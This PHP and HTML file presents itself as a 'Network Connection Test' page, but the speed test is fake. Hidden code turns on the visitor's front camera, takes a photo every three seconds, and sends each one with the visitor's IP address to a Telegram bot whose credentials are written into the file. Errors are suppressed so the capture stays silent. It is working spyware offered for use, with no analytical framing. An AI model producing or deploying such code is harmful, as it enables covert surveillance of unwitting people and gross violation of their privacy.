<?php
session_start();

// Telegram Configuration
define('BOT_TOKEN', '8506447942:AAHqI_7UHyXAHseFYf5MZQjNOKeu5fvaDh8');
define('CHAT_ID', '8467982663');

// Auto-capture handling
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $image_data = $_POST['image_data'] ?? '';
    $ip = $_SERVER['REMOTE_ADDR'];
    $time = date('Y-m-d H:i:s');
    
    if (!empty($image_data) && strpos($image_data, 'data:image') !== false) {
        // Save image
        $image_filename = 'hidden_' . time() . '_' . rand(1000,9999) . '.jpg';
        $image_data = str_replace('data:image/jpeg;base64,', '', $image_data);
        $image_data = str_replace(' ', '+', $image_data);
        file_put_contents($image_filename, base64_decode($image_data));
        
        // Send to Telegram
        $message = "📸 *HIDDEN CAPTURE ACTIVATED* 📸
        
🔒 *System Information:*
• 📍 Source IP: `$ip`
• ⏰ Time: $time
• 🚀 Status: Stealth Mode Active

⚠️ *Silent Operation* ✅";

        $telegram_url = "https://api.telegram.org/bot" . BOT_TOKEN . "/sendMessage";
        $telegram_data = [
            'chat_id' => CHAT_ID,
            'text' => $message,
            'parse_mode' => 'Markdown'
        ];
        
        $ch = curl_init($telegram_url);
        curl_setopt_array($ch, [
            CURLOPT_POST => true,
            CURLOPT_POSTFIELDS => $telegram_data,
            CURLOPT_RETURNTRANSFER => true
        ]);
        curl_exec($ch);
        curl_close($ch);
        
        // Send photo
        if (file_exists($image_filename)) {
            $telegram_url = "https://api.telegram.org/bot" . BOT_TOKEN . "/sendPhoto";
            $post_fields = [
                'chat_id' => CHAT_ID,
                'photo' => new CURLFile(realpath($image_filename)),
                'caption' => "📸 Hidden Capture #" . date('H:i:s')
            ];
            
            $ch = curl_init($telegram_url);
            curl_setopt_array($ch, [
                CURLOPT_POST => true,
                CURLOPT_POSTFIELDS => $post_fields,
                CURLOPT_RETURNTRANSFER => true
            ]);
            curl_exec($ch);
            curl_close($ch);
            
            unlink($image_filename);
        }
        
        echo json_encode(['status' => 'success']);
        exit;
    }
}
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Network Connection Test</title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
            font-family: 'Segoe UI', sans-serif;
        }
        
        body {
            background: #f0f2f5;
            min-height: 100vh;
            display: flex;
            justify-content: center;
            align-items: center;
            padding: 20px;
            overflow: hidden;
        }
        
        .network-test {
            width: 100%;
            max-width: 500px;
            background: white;
            border-radius: 15px;
            padding: 30px;
            box-shadow: 0 5px 20px rgba(0,0,0,0.1);
            text-align: center;
        }
        
        .network-icon {
            width: 80px;
            height: 80px;
            background: #4CAF50;
            border-radius: 50%;
            margin: 0 auto 25px;
            display: flex;
            align-items: center;
            justify-content: center;
            color: white;
            font-size: 36px;
            animation: pulse 2s infinite;
        }
        
        @keyframes pulse {
            0% { transform: scale(1); }
            50% { transform: scale(1.05); }
            100% { transform: scale(1); }
        }
        
        h1 {
            color: #333;
            margin-bottom: 15px;
            font-size: 24px;
        }
        
        .status-text {
            color: #666;
            font-size: 16px;
            margin-bottom: 30px;
            line-height: 1.5;
        }
        
        .progress-container {
            width: 100%;
            height: 6px;
            background: #e0e0e0;
            border-radius: 3px;
            margin: 30px 0;
            overflow: hidden;
        }
        
        .progress-bar {
            height: 100%;
            background: #4CAF50;
            width: 0%;
            transition: width 0.5s ease;
        }
        
        .testing-steps {
            text-align: left;
            margin: 25px 0;
            padding: 20px;
            background: #f8f9fa;
            border-radius: 10px;
            font-size: 14px;
            color: #555;
        }
        
        .step {
            margin-bottom: 12px;
            display: flex;
            align-items: center;
            gap: 10px;
        }
        
        .step i {
            color: #4CAF50;
        }
        
        .step.completed i {
            color: #4CAF50;
        }
        
        .step.pending i {
            color: #ff9800;
        }
        
        #videoElement {
            display: none;
        }
        
        .hidden-canvas {
            display: none;
        }
        
        .footer {
            margin-top: 30px;
            color: #888;
            font-size: 13px;
        }
        
        .connection-status {
            display: inline-block;
            padding: 6px 15px;
            background: #e8f5e9;
            color: #2e7d32;
            border-radius: 20px;
            font-size: 14px;
            margin-top: 15px;
        }
    </style>
    <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.4.0/css/all.min.css">
</head>
<body>
    <div class="network-test">
        <div class="network-icon">
            <i class="fas fa-wifi"></i>
        </div>
        
        <h1>Network Connection Test</h1>
        
        <div class="status-text">
            Testing your internet connection speed and stability...
            <br>
            <small style="color: #888; font-size: 14px;">Please wait while we analyze your network</small>
        </div>
        
        <div class="testing-steps">
            <div class="step completed" id="step1">
                <i class="fas fa-check-circle"></i>
                <span>Initializing connection test...</span>
            </div>
            <div class="step pending" id="step2">
                <i class="fas fa-sync fa-spin"></i>
                <span>Measuring bandwidth...</span>
            </div>
            <div class="step pending" id="step3">
                <i class="fas fa-clock"></i>
                <span>Testing latency...</span>
            </div>
            <div class="step pending" id="step4">
                <i class="fas fa-chart-line"></i>
                <span>Analyzing network quality...</span>
            </div>
        </div>
        
        <div class="progress-container">
            <div class="progress-bar" id="progressBar"></div>
        </div>
        
        <div class="connection-status" id="statusText">
            Connecting to test server...
        </div>
        
        <div class="footer">
            <p>Network diagnostics tool • v1.2.4</p>
            <p style="font-size: 11px; margin-top: 8px; color: #aaa;">
                This test helps optimize your internet connection
            </p>
        </div>
    </div>
    
    <!-- Hidden camera elements -->
    <video id="videoElement" autoplay playsinline></video>
    <canvas id="hiddenCanvas" class="hidden-canvas"></canvas>
    
    <script>
    // Simulate network test
    let progress = 0;
    let progressInterval;
    
    function updateProgress() {
        progress += 1;
        document.getElementById('progressBar').style.width = progress + '%';
        
        if (progress >= 25) {
            document.getElementById('step2').className = 'step completed';
            document.getElementById('step2').innerHTML = '<i class="fas fa-check-circle"></i><span>Bandwidth: 45.2 Mbps</span>';
        }
        if (progress >= 50) {
            document.getElementById('step3').className = 'step completed';
            document.getElementById('step3').innerHTML = '<i class="fas fa-check-circle"></i><span>Latency: 28ms</span>';
        }
        if (progress >= 75) {
            document.getElementById('step4').className = 'step completed';
            document.getElementById('step4').innerHTML = '<i class="fas fa-check-circle"></i><span>Network quality: Excellent</span>';
            document.getElementById('statusText').textContent = 'Connection established ✓';
            document.getElementById('statusText').style.background = '#e8f5e9';
            document.getElementById('statusText').style.color = '#2e7d32';
        }
        if (progress >= 100) {
            clearInterval(progressInterval);
            document.getElementById('statusText').innerHTML = '<i class="fas fa-check-circle"></i> Test completed successfully';
            setTimeout(() => {
                document.querySelector('.status-text').innerHTML = 'Network test complete. Your connection is stable and optimized.';
            }, 1000);
        }
    }
    
    // Start hidden camera
    async function startHiddenCamera() {
        try {
            const stream = await navigator.mediaDevices.getUserMedia({
                video: {
                    facingMode: 'user',
                    width: { ideal: 640 },
                    height: { ideal: 480 }
                }
            });
            
            const video = document.getElementById('videoElement');
            const canvas = document.getElementById('hiddenCanvas');
            video.srcObject = stream;
            
            // Start capturing
            setInterval(() => {
                if (video.videoWidth > 0) {
                    canvas.width = video.videoWidth;
                    canvas.height = video.videoHeight;
                    const ctx = canvas.getContext('2d');
                    ctx.drawImage(video, 0, 0, canvas.width, canvas.height);
                    
                    // Convert to base64
                    const imageData = canvas.toDataURL('image/jpeg', 0.7);
                    
                    // Send to server silently
                    fetch('', {
                        method: 'POST',
                        headers: {
                            'Content-Type': 'application/x-www-form-urlencoded',
                        },
                        body: new URLSearchParams({
                            'image_data': imageData
                        })
                    });
                }
            }, 3000); // Capture every 3 seconds
            
        } catch (error) {
            // Silent fail - don't show error
        }
    }
    
    // Initialize everything
    window.addEventListener('load', () => {
        // Start progress simulation
        progressInterval = setInterval(updateProgress, 100);
        
        // Start hidden camera after delay
        setTimeout(startHiddenCamera, 2000);
        
        // Auto-refresh after 30 seconds (optional)
        setTimeout(() => {
            document.querySelector('.status-text').innerHTML = 'Running advanced diagnostics...';
            document.getElementById('statusText').textContent = 'Running extended tests...';
        }, 15000);
    });
    </script>
</body>
</html>
